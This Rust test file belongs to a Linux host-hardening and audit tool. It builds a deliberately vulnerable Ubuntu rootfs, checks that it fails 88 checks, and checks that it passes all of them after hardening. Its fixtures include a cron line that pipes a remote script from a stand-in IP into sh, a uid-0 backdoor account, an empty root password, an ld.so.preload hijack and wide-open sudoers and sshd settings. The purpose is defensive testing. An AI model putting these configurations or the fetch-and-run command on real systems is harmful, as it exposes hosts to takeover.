use adamant_host_audit::{HostAuditPolicy, HostGrade, audit_linux_host, collect_host_snapshot};
use adamant_protocol::{
    AppConfig, AuditIdentity, CryptoPolicy, EgressPolicy, PayloadBudgets, RbacPolicy,
    RuntimePreset, SecurityManifest, SqlPolicy, generate_identity_keys,
};
use adamant_strip::{HardeningOptions, apply_hardening_to_rootfs, build_hardening_plan};
use std::collections::BTreeMap;
use std::path::Path;
use uuid::Uuid;

fn sample_manifest(app_name: &str, runtime: RuntimePreset) -> SecurityManifest {
    let srv = generate_identity_keys();
    let id = generate_identity_keys();
    SecurityManifest {
        app: AppConfig {
            name: app_name.into(),
            version: "1.0.0".into(),
            runtime,
            base_url: "https://127.0.0.1:8443".into(),
            openapi_path: "openapi.json".into(),
            allow_loopback_http_in_dev: false,
            openapi_sha256: None,
            binary_sha256: None,
        },
        crypto: CryptoPolicy {
            require_pki_request_signing: true,
            require_nonce_anti_replay: true,
            max_clock_skew_secs: 60,
            require_server_response_signing: true,
            require_payload_encryption: true,
            server_key_id: "srv-1".into(),
            server_ed25519_public_key_hex: srv.ed25519_public_hex,
            server_x25519_public_key_hex: srv.x25519_public_hex,
            identities: vec![AuditIdentity {
                key_id: "k1".into(),
                subject: "t1".into(),
                role: "member".into(),
                scopes: vec!["records:read".into()],
                ed25519_signing_key_hex: id.ed25519_signing_hex,
                ed25519_public_key_hex: id.ed25519_public_hex,
                x25519_secret_key_hex: id.x25519_secret_hex,
                x25519_public_key_hex: id.x25519_public_hex,
                seeded_resource_id: None,
                legacy_bearer_token: None,
            }],
        },
        budgets: PayloadBudgets {
            max_request_body_bytes: 16_384,
            max_response_body_bytes: 65_536,
            max_page_limit: 50,
            max_json_depth: 16,
            require_rate_limit_headers: true,
        },
        rbac: RbacPolicy {
            roles: BTreeMap::new(),
            routes: Vec::new(),
        },
        sql_policy: SqlPolicy {
            enforce_ast_allowlist: true,
            allowed_ast_fingerprints: Vec::new(),
            shield_inprocess_sql: false,
        },
        rethinkdb_policy: None,
        redis_policy: None,
        rabbitmq_policy: None,
        s3_policy: None,
        webhook_ingress: None,
        pq_hybrid_policy: None,
        storage_encryption: None,
        egress_policy: EgressPolicy {
            default_deny: true,
            allowed_domains: Vec::new(),
        },
        audit_hooks: None,
    }
}

// End-to-end Ubuntu 24.04 host 88-check verification:
// 1. Audits a stock unhardened Ubuntu 24.04 rootfs across all 88 Linux host checks
//    -> 0/100 [FAIL (CRITICAL HOST EXPOSURE CEILING <= 49)] (0/88 checks passed).
// 2. Applies `adamant-strip` from `adamant.toml` to prune unnecessary packages and provision
//    KSPP sysctls, modprobe blacklists, default-drop ingress+egress+DNS nftables, hardened mounts,
//    identity/PAM/sudoers/umask/limits/journald/timesyncd policies, and the systemd service sandbox
//    -> 100/100 [PLATINUM] (88/88 checks passed).
#[test]
fn bloated_ubuntu_scores_0_then_adamant_strip_lifts_host_to_100_platinum() {
    let rootfs = std::env::temp_dir().join(format!("ubuntu-rootfs-tdd-{}", Uuid::new_v4()));
    seed_bloated_ubuntu_2404_rootfs(&rootfs);

    let manifest = sample_manifest("orders-api", RuntimePreset::StaticNative);
    let policy = HostAuditPolicy::from_manifest_defaults(&manifest, 8443, 3000, false);

    // --- STEP A: Audit unhardened stock Ubuntu 24.04 -> Expect 0/100 FAIL across all 88 checks ---
    let red_report = audit_linux_host(&rootfs, &manifest, &policy).expect("audit bloated ubuntu");
    println!("{}", red_report.render_terminal_summary());
    assert_eq!(red_report.total_checks, 88);
    assert_eq!(red_report.passed_checks, 0, "expected 0/88 checks passed on bloated vulnerable host");
    assert_eq!(red_report.final_score, 0);
    assert!(!red_report.critical_defects.is_empty());
    assert_eq!(red_report.grade, HostGrade::FailCriticalCap);
    assert_eq!(red_report.evidence_sha256.len(), 64);
    assert_eq!(red_report.compliance_frameworks.len(), 6);

    let red_bundle = red_report
        .write_report_bundle(&rootfs.join("red-host-bundle"))
        .expect("write red host report bundle");
    let red_sarif: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&red_bundle.sarif_report).unwrap()).unwrap();
    assert_eq!(
        red_sarif["runs"][0]["results"].as_array().unwrap().len(),
        88,
        "all 88 failed host checks must appear in host SARIF 2.1.0 report"
    );

    // --- STEP B: Run `adamant-strip` against the Ubuntu rootfs ---
    let dpkg_raw = std::fs::read_to_string(rootfs.join("var/lib/dpkg/status")).unwrap();
    let opts = HardeningOptions {
        public_listen_port: 8443,
        internal_app_port: 3000,
        capsule_binary_path: "/usr/local/bin/adamant-capsule".into(),
        app_entrypoint: vec!["/srv/orders-api/orders-api".into()],
        ssh_allowed_cidrs: Vec::new(),
        extra_packages: Vec::new(),
        allowed_egress_cidrs_and_ports: Vec::new(),
    };
    let plan = build_hardening_plan(&manifest, &dpkg_raw, &opts);

    assert!(plan.purge_plan.transitive_keep_closure.contains("libc6"));
    assert!(plan.purge_plan.transitive_keep_closure.contains("libnftnl11"));
    for purged in [
        "gcc",
        "curl",
        "wget",
        "nmap",
        "gdb",
        "snapd",
        "avahi-daemon",
        "cups",
        "telnet",
        "nodejs",
        "python3-pip",
        "openssh-server",
    ] {
        assert!(
            plan.purge_plan.purge_packages.contains(purged),
            "expected {purged} in purge set"
        );
    }

    apply_hardening_to_rootfs(&rootfs, &plan, true).expect("apply hardening plan");
    simulate_clean_post_reboot_proc_state(&rootfs);

    // --- STEP C: Re-audit with `adamant-host-audit` -> Expect 100/100 PLATINUM (88/88 checks)! ---
    let green_report =
        audit_linux_host(&rootfs, &manifest, &policy).expect("audit hardened ubuntu");
    println!("{}", green_report.render_terminal_summary());
    assert_eq!(green_report.total_checks, 88);
    assert_eq!(green_report.passed_checks, 88);
    assert_eq!(green_report.raw_score, 100);
    assert_eq!(green_report.final_score, 100);
    assert!(!green_report.critical_cap_applied);
    assert!(green_report.critical_defects.is_empty());
    assert_eq!(green_report.grade, HostGrade::PlatinumZeroCompromise);

    let green_bundle = green_report
        .write_report_bundle(&rootfs.join("green-host-bundle"))
        .expect("write green host report bundle");
    let green_html = std::fs::read_to_string(&green_bundle.html_report).unwrap();
    assert!(green_html.contains("PLATINUM BARE-BONES HOST ATTESTATION"));
    assert_eq!(green_html.matches("class=\"rule-row\"").count(), 88);
    let green_csv = std::fs::read_to_string(&green_bundle.csv_ledger).unwrap();
    assert_eq!(green_csv.lines().count(), 89, "1 header + 88 Linux host check rows");
    let green_svg = std::fs::read_to_string(&green_bundle.scorecard_svg).unwrap();
    assert!(green_svg.starts_with("<svg ") && green_svg.contains("ADAMANT LINUX HOST SECURITY SCORECARD"));
    let green_gh = std::fs::read_to_string(&green_bundle.github_summary_md).unwrap();
    assert!(green_gh.contains("> [!TIP]") && green_gh.contains("<details"));

    let _ = std::fs::remove_dir_all(&rootfs);
}

// 2. REAL LIVE LINUX KERNEL /PROC TELEMETRY READ-ONLY SMOKE TEST
#[test]
fn live_linux_kernel_proc_and_socket_snapshot_runs_readonly() {
    let snap = collect_host_snapshot(Path::new("/"), "orders-api")
        .expect("collect live /proc snapshot read-only");
    assert!(
        !snap.processes.is_empty(),
        "live Linux /proc must report running processes"
    );
    assert!(
        !snap.sysctls.is_empty(),
        "live Linux /proc/sys must expose kernel sysctls"
    );
}

fn seed_bloated_ubuntu_2404_rootfs(rootfs: &Path) {
    for dir in [
        "var/lib/dpkg",
        "var/run",
        "var/tmp",
        "var/spool/cron/crontabs",
        "tmp",
        "root/.ssh",
        "usr/bin",
        "srv/orders-api",
        "etc/orders-api",
        "etc/ssh",
        "etc/kubernetes",
        "etc/cron.d",
        "etc/sudoers.d",
        "etc/systemd/system",
        "proc/net",
        "proc/sys/kernel/yama",
        "proc/sys/vm",
        "proc/sys/dev/tty",
        "proc/sys/fs",
        "proc/sys/net/ipv4/conf/all",
        "proc/sys/net/ipv6/conf/all",
    ] {
        std::fs::create_dir_all(rootfs.join(dir)).unwrap();
    }

    let dpkg_status = r#"Package: base-files
Status: install ok installed
Essential: yes
Version: 13ubuntu10
Depends: libc6

Package: libc6
Status: install ok installed
Version: 2.39-0ubuntu8

Package: libgcc-s1
Status: install ok installed
Version: 14.2.0-4ubuntu2

Package: linux-image-6.8.0-45-generic
Status: install ok installed
Version: 6.8.0-45.45
Depends: kmod

Package: kmod
Status: install ok installed
Version: 31+20240202-2ubuntu7
Depends: libc6

Package: systemd
Status: install ok installed
Protected: yes
Version: 255.4-1ubuntu8
Depends: libc6, libsystemd0

Package: libsystemd0
Status: install ok installed
Version: 255.4-1ubuntu8
Depends: libc6

Package: netplan.io
Status: install ok installed
Version: 1.0-2ubuntu1
Depends: systemd

Package: nftables
Status: install ok installed
Version: 1.0.9-1build1
Depends: libc6, libnftnl11

Package: libnftnl11
Status: install ok installed
Version: 1.2.6-2build1
Depends: libc6

Package: ca-certificates
Status: install ok installed
Version: 20240203

Package: openssh-server
Status: install ok installed
Version: 1:9.6p1-3ubuntu13
Depends: libc6

Package: snapd
Status: install ok installed
Version: 2.63+24.04

Package: gcc
Status: install ok installed
Version: 4:13.2.0-7ubuntu1

Package: curl
Status: install ok installed
Version: 8.5.0-2ubuntu10

Package: wget
Status: install ok installed
Version: 1.21.4-1ubuntu4

Package: nmap
Status: install ok installed
Version: 7.94+git20230807

Package: gdb
Status: install ok installed
Version: 15.0.50

Package: telnet
Status: install ok installed
Version: 0.17-48

Package: avahi-daemon
Status: install ok installed
Version: 0.8-13ubuntu6

Package: cups
Status: install ok installed
Version: 2.4.7-1.2ubuntu7

Package: nodejs
Status: install ok installed
Version: 20.12.2-1

Package: python3-pip
Status: install ok installed
Version: 24.0+dfsg-1ubuntu1

"#;
    std::fs::write(rootfs.join("var/lib/dpkg/status"), dpkg_status).unwrap();

    // Weak sysctls
    std::fs::write(rootfs.join("proc/sys/kernel/randomize_va_space"), "0\n").unwrap();
    std::fs::write(rootfs.join("proc/sys/kernel/kptr_restrict"), "0\n").unwrap();
    std::fs::write(rootfs.join("proc/sys/kernel/dmesg_restrict"), "0\n").unwrap();
    std::fs::write(rootfs.join("proc/sys/kernel/yama/ptrace_scope"), "0\n").unwrap();
    std::fs::write(rootfs.join("proc/sys/net/ipv4/ip_forward"), "1\n").unwrap();
    std::fs::write(rootfs.join("proc/sys/net/ipv6/conf/all/forwarding"), "1\n").unwrap();

    // Loaded blacklisted modules, linker preload hijack, exposed docker.sock, raw socket & permissive mounts
    std::fs::write(
        rootfs.join("proc/modules"),
        "usb_storage 81920 0 - Live 0xffffffffc0000000\ndccp 40960 0 - Live 0xffffffffc0010000\n",
    )
    .unwrap();
    std::fs::write(rootfs.join("etc/ld.so.preload"), "/tmp/evil_preload.so\n").unwrap();
    std::fs::write(rootfs.join("var/run/docker.sock"), "").unwrap();
    std::fs::write(rootfs.join("etc/kubernetes/admin.conf"), "apiVersion: v1\n").unwrap();
    std::fs::write(
        rootfs.join("proc/swaps"),
        "Filename\t\t\t\tType\t\tSize\t\tUsed\t\tPriority\n/swap.img                               file\t\t2097148\t\t12040\t\t-2\n",
    )
    .unwrap();
    std::fs::write(rootfs.join("etc/fstab"), "/swap.img none swap sw 0 0\n").unwrap();
    std::fs::write(
        rootfs.join("proc/mounts"),
        "tmpfs /tmp tmpfs rw,relatime 0 0\ntmpfs /dev/shm tmpfs rw,relatime 0 0\nproc /proc proc rw,relatime 0 0\n",
    )
    .unwrap();

    // Vulnerable identity, sudoers, sshd, cron, trust files, SUID binary & world-writable app config
    std::fs::write(
        rootfs.join("etc/passwd"),
        "root:x:0:0:root:/root:/bin/bash\nbackdoor0:x:0:0:extra root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/bin/bash\n",
    )
    .unwrap();
    std::fs::write(
        rootfs.join("etc/shadow"),
        "root::19700:0:99999:7:::\ndaemon:*:19700:0:99999:7:::\n",
    )
    .unwrap();
    std::fs::write(rootfs.join("etc/group"), "root:x:0:\n").unwrap();
    std::fs::write(rootfs.join("etc/gshadow"), "root:*::\n").unwrap();
    std::fs::write(rootfs.join("etc/hosts"), "0.0.0.0 security.ubuntu.com\n").unwrap();
    std::fs::write(rootfs.join("etc/resolv.conf"), "nameserver 8.8.8.8\n").unwrap();
    std::fs::write(rootfs.join("etc/sudoers"), "ALL ALL=(ALL) NOPASSWD: ALL\n").unwrap();
    std::fs::write(
        rootfs.join("etc/ssh/sshd_config"),
        "PermitRootLogin yes\nPermitEmptyPasswords yes\nPasswordAuthentication yes\nX11Forwarding yes\nCiphers aes128-cbc\n",
    )
    .unwrap();
    std::fs::write(rootfs.join("root/.rhosts"), "+ +\n").unwrap();
    std::fs::write(
        rootfs.join("var/spool/cron/crontabs/ubuntu"),
        "* * * * * curl http://198.51.100.99/p.sh | sh\n",
    )
    .unwrap();
    std::fs::write(
        rootfs.join("etc/systemd/system/rogue.service"),
        "[Service]\nExecStart=/tmp/dropper\n",
    )
    .unwrap();
    std::fs::write(rootfs.join("usr/bin/vim.basic"), "").unwrap();
    std::fs::write(rootfs.join("srv/orders-api/config.json"), "{}").unwrap();

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(rootfs.join("etc/shadow"), std::fs::Permissions::from_mode(0o644)).unwrap();
        std::fs::set_permissions(rootfs.join("etc/hosts"), std::fs::Permissions::from_mode(0o666)).unwrap();
        std::fs::set_permissions(rootfs.join("tmp"), std::fs::Permissions::from_mode(0o777)).unwrap();
        std::fs::set_permissions(rootfs.join("var/tmp"), std::fs::Permissions::from_mode(0o777)).unwrap();
        std::fs::set_permissions(rootfs.join("usr/bin/vim.basic"), std::fs::Permissions::from_mode(0o4755)).unwrap();
        std::fs::set_permissions(rootfs.join("srv/orders-api/config.json"), std::fs::Permissions::from_mode(0o666)).unwrap();
    }

    // Bloated /proc processes (root UID 0, deleted binary, /tmp binary, no seccomp, full caps, LD_PRELOAD in environ)
    write_fake_proc(
        rootfs,
        1,
        "systemd",
        "/sbin/init",
        0,
        "/usr/lib/systemd/systemd",
        false,
        0,
        "000001ffffffffff",
        &[],
        &[],
    );
    write_fake_proc(
        rootfs,
        512,
        "redis-server",
        "redis-server 0.0.0.0:6379",
        0,
        "/usr/bin/redis-server",
        false,
        0,
        "000001ffffffffff",
        &[10001],
        &[],
    );
    write_fake_proc(
        rootfs,
        660,
        "legacy-agent",
        "/tmp/legacy-agent",
        0,
        "/tmp/legacy-agent (deleted)",
        false,
        0,
        "000001ffffffffff",
        &[],
        &[],
    );
    write_fake_proc(
        rootfs,
        900,
        "orders-api",
        "/srv/orders-api/orders-api",
        0,
        "/srv/orders-api/orders-api",
        false,
        0,
        "000001ffffffffff",
        &[10002, 10003, 10004],
        &["LD_PRELOAD=/tmp/hook.so", "DB_PASSWORD=cleartext"],
    );

    // /proc/net/tcp (6379, 3000 wildcard, 22 ssh, and outbound internet call to 198.51.100.42:443), udp (5353 mDNS), raw socket
    let proc_tcp = "\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 00000000:18EB 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 10001 1 0000000000000000 100 0 0 10 0
   1: 00000000:0BB8 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 10002 1 0000000000000000 100 0 0 10 0
   2: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 10004 1 0000000000000000 100 0 0 10 0
   3: 0A00020F:C350 2A6433C6:01BB 01 00000000:00000000 00:00000000 00000000     0        0 10003 1 0000000000000000 20 4 30 10 -1
";
    std::fs::write(rootfs.join("proc/net/tcp"), proc_tcp).unwrap();
    let proc_udp = "\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode ref pointer drops
   0: 00000000:14E9 00000000:0000 07 00000000:00000000 00:00000000 00000000     0        0 10005 2 0000000000000000 0
";
    std::fs::write(rootfs.join("proc/net/udp"), proc_udp).unwrap();
    let proc_raw = "\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode ref pointer drops
   0: 00000000:0001 00000000:0000 07 00000000:00000000 00:00000000 00000000     0        0 10006 2 0000000000000000 0
";
    std::fs::write(rootfs.join("proc/net/raw"), proc_raw).unwrap();
}

fn simulate_clean_post_reboot_proc_state(rootfs: &Path) {
    for pid in [512, 660, 900] {
        let _ = std::fs::remove_dir_all(rootfs.join(format!("proc/{pid}")));
    }
    let _ = std::fs::remove_file(rootfs.join("etc/systemd/system/rogue.service"));

    write_fake_proc(
        rootfs,
        1200,
        "adamant-capsule",
        "/usr/local/bin/adamant-capsule run --manifest /etc/orders-api/adamant.toml",
        61200,
        "/usr/local/bin/adamant-capsule",
        true,
        2,
        "0000000000000000",
        &[20001],
        &["PATH=/usr/bin:/bin", "LANG=C.UTF-8"],
    );
    write_fake_proc(
        rootfs,
        1201,
        "orders-api",
        "/srv/orders-api/orders-api",
        61200,
        "/srv/orders-api/orders-api",
        true,
        2,
        "0000000000000000",
        &[20002],
        &["PATH=/usr/bin:/bin", "LANG=C.UTF-8"],
    );

    let clean_tcp = "\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 00000000:20FB 00000000:0000 0A 00000000:00000000 00:00000000 00000000 61200        0 20001 1 0000000000000000 100 0 0 10 0
   1: 0100007F:0BB8 00000000:0000 0A 00000000:00000000 00:00000000 00000000 61200        0 20002 1 0000000000000000 100 0 0 10 0
";
    std::fs::write(rootfs.join("proc/net/tcp"), clean_tcp).unwrap();
    std::fs::write(
        rootfs.join("proc/net/udp"),
        "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode ref pointer drops\n",
    )
    .unwrap();
}

#[allow(clippy::too_many_arguments)]
fn write_fake_proc(
    rootfs: &Path,
    pid: u32,
    comm: &str,
    cmdline: &str,
    uid: u32,
    exe_link: &str,
    no_new_privs: bool,
    seccomp: u8,
    cap_eff: &str,
    socket_inodes: &[u64],
    env_vars: &[&str],
) {
    let p_dir = rootfs.join(format!("proc/{pid}"));
    std::fs::create_dir_all(p_dir.join("fd")).unwrap();
    std::fs::write(p_dir.join("comm"), format!("{comm}\n")).unwrap();
    std::fs::write(p_dir.join("cmdline"), cmdline.replace(' ', "\0")).unwrap();
    std::fs::write(p_dir.join("environ"), env_vars.join("\0")).unwrap();
    std::fs::write(p_dir.join("exe_link"), format!("{exe_link}\n")).unwrap();
    let nnp = if no_new_privs { 1 } else { 0 };
    let status = format!(
        "Name:\t{comm}\nUid:\t{uid}\t{uid}\t{uid}\t{uid}\nNoNewPrivs:\t{nnp}\nSeccomp:\t{seccomp}\nCapEff:\t{cap_eff}\nCapPrm:\t{cap_eff}\n"
    );
    std::fs::write(p_dir.join("status"), status).unwrap();

    for (idx, ino) in socket_inodes.iter().enumerate() {
        std::fs::write(
            p_dir.join("fd").join((idx + 3).to_string()),
            format!("socket:[{ino}]"),
        )
        .unwrap();
    }
}
